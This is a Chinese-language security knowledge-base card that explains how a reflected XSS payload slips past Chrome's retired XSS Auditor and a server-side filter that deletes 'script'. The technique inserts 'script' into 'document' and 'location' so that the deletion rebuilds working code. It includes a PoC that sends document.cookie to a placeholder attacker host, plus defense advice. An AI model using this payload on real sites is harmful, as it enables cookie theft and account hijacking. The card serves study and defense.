---
id: web-generic-xss-auditor-script-strip-identifier-rebuild-bypass
title: X-XSS-Protection 1;mode=block + 服务端把 script 替换为空：用大小写 <Script> 与 docuscriptment/loscriptcation 混淆，删后恰好还原 document/location 且响应与 URL 失配绕过 XSS Auditor
type: scenario
domain: web
path: web/generic/xss
technique: xss-auditor-script-strip-identifier-rebuild-bypass
tags:
- xss
- xss-auditor
- x-xss-protection
- filter-bypass
- chrome
- script-strip
- legacy-browser
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-18'
verification:
  verified_by: V1361
  verified_at: '2026-12-18T14:08:10+08:00'
  notes: '已对照原文与图 44-47（含 46 放大）核对：服务端把小写 script 替换为空（图 44 显示 <>alert(1)</>）、响应头 X-XSS-Protection: 1; mode=block 与 CSP script-src ''self'' ''unsafe-inline''（图 46）；payload <Script>docuscriptment.loscriptcation=... 经删除 script 后还原 document.location，图 47 Referer 与收到 flag 证实，卡片一致。未验证点：未在旧版 Chrome 实测 Auditor 行为。原文无受影响版本声明，未设 versions；无竞赛或题目名与来源信息。'
url: /docs/web/generic/xss/web-generic-xss-auditor-script-strip-identifier-rebuild-bypass/
draft: false
kb_aliases:
- XSS Auditor script 替换 绕过
- docuscriptment 混淆
- X-XSS-Protection mode=block 绕过
- script 关键字 删除 还原 document
- 反射比对失配
- script strip identifier rebuild
---

## 一句话结论

页面同时有 Chrome XSS Auditor（响应头 `X-XSS-Protection: 1; mode=block`）和服务端“把小写 `script` 替换为空”的过滤时：用混合大小写 `<Script>`（服务端区分大小写、替换不掉，HTML 里仍是 script 标签），正文写 `docuscriptment.loscriptcation=...` 这类含小写 `script` 的标识符——服务端删掉 `script` 后恰好还原成 `document.location=...`，而响应文本与 URL 里原始 payload 不一致，XSS Auditor 的反射比对对不上而不拦截，脚本照常执行。

## 原理

- **XSS Auditor**（旧版 Chrome/Chromium 4–78，由 `X-XSS-Protection: 1; mode=block` 开启）：渲染前把响应中可疑的反射 token 与请求 URL 原文比对，一致就判定反射型 XSS 并拦截；绕过的关键是让响应与 URL 不是逐字一致（reflection mismatch）。
- **服务端过滤**：只把小写 `script` 字符串替换为空（原文前一关：`<script>alert(1)</script>` → `<>alert(1)</>`，用 `<scriscriptpt>` 双写可还原 `<script>`）。本关直接 `<Script>` 大小写绕过服务端替换（`<Script>` 在 HTML 解析时大小写不敏感）。
- **构造“响应 ≠ URL”**：payload 写 `docuscriptment`（document 中插入 script）、`loscriptcation`（location 中插入 script）——服务端删掉小写 `script` 后响应变 `document.location=...`，URL 中却是 `docuscriptment...`，Auditor 拿 URL 原文比对响应 token 对不上，判不是反射攻击 → 放行；浏览器把 `<Script>document.location=...` 正常执行。
- **原文实测顺序**：双写 script 不生效 → 大小写 `<Script>` 仍收不到 cookie → 看响应头发现 `X-XSS-Protection: 1; mode=block` → 用 script 混淆代码后收到 cookie。

## 触发条件

- 旧版本 Chrome/Chromium 等启用 XSS Auditor，响应头 `X-XSS-Protection: 1; mode=block`（Chrome 78 起移除，仅影响旧环境）。
- 服务端对输入/响应做大小写敏感的 `script` → 空 的字符串替换，且反射上下文是 HTML（能写标签）。
- 服务端替换会产生响应与 URL 的差异（如 `docuscriptment`）。
- 浏览器 HTML 解析器接受 `<Script>`（大小写不敏感）。

## 利用步骤

1. 试直接 `<script>...`（被替换为空）与 `<Script>` 大小写（仍收不到 cookie）。
2. 抓响应头看到 `X-XSS-Protection: 1; mode=block`，判断是 XSS Auditor 在拦。
3. 构造 payload：`<Script>docuscriptment.loscriptcation=\`http://attacker/?${document.cookie}\`</sCript>`。
4. 服务端删掉其中的小写 `script` → 响应为 `<Script>document.location=...`，与 URL 中 `docuscriptment/loscriptcation` 不一致 → Auditor 不拦 → 执行 → cookie 外带。

## PoC

```text
# 反射 URL（原文写法改写为占位域名）：
?q=<Script>docuscriptment.loscriptcation=`http://attacker.example/?${document.cookie}`</sCript>

# 服务端删掉小写 "script" 后浏览器收到的响应：
<Script>document.location=`http://attacker.example/?${document.cookie}`</Script>
```

## 变体与关联

- **同机制另一类失配**：[[web-generic-xss-chrome-xss-auditor-reflection-mismatch-bypass]]（实体编码/固定字符串替换使响应与 URL 不一致）。
- **大小写/双写/实体过滤绕过**：[[web-generic-xss-filter-bypass-encoding-obfuscation]]、[[web-generic-xss-uppercase-transform-entity-long-s-bypass]]。
- **变体**：只要服务端会“删/替换某子串”，就可用含该子串的 JS 标识符/关键字让删除后恰好拼回（如 `docuscriptment`→document）；也可用注释/字符串拼接而不依赖删除。
- **边界**：现代 Chrome 已无 XSS Auditor，X-XSS-Protection 被忽略；没有 Auditor 时这仍是一条服务端过滤绕过（响应同样被还原为可执行脚本）。若服务端把 `script` 不区分大小写删掉，本方法不成立。

## 检测与防御

- 检测：`X-XSS-Protection: 1; mode=block` 已过时，仅旧环境有防护；WAF 关注 `docuscriptment`/`loscriptcation` 一类“含 script 的拼接词”；服务端替换过滤会把响应改写成危险代码。
- 防御：不要用字符串替换做 XSS 过滤（用上下文输出编码/白名单）；升级浏览器（Auditor 已移除）；CSP 限制内联与外部脚本。
- 审计：检查“过滤 script 字符串”的实现是大小写敏感与否，以及删除后是否反而拼出了可执行代码。
